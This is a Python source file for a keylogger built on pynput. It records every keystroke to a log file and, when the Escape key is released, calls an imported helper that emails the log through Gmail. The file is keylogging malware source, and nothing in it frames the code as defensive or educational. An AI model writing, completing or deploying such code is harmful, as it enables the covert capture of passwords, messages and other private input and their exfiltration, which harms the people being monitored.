from pynput import keyboard
from datetime import datetime
from utils import get_log_path
from smtpkey import send_log_via_gmail

log_file = get_log_path()

with open(log_file, "w") as f:
    pass

def init_log_file():
    with open(log_file, "a") as f:
        f.write("\n--- Logging Started: {} ---\n".format(datetime.now()))

"""def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(f"{key.char}")
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f"[{key}]")"""

def on_press(key):
    with open(log_file, "a") as f:
        if hasattr(key, "char") and key.char is not None:
            f.write(f"{key.char}")
        else:
            if key == keyboard.Key.space:
                f.write(f"{" "}")  # write the parameter instead of <Key.space>
            else:
                f.write(f"[{key}]")


def on_release(key):
    if key == keyboard.Key.esc:
        send_log_via_gmail()
        return False
    

def start_logger():
    init_log_file()
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
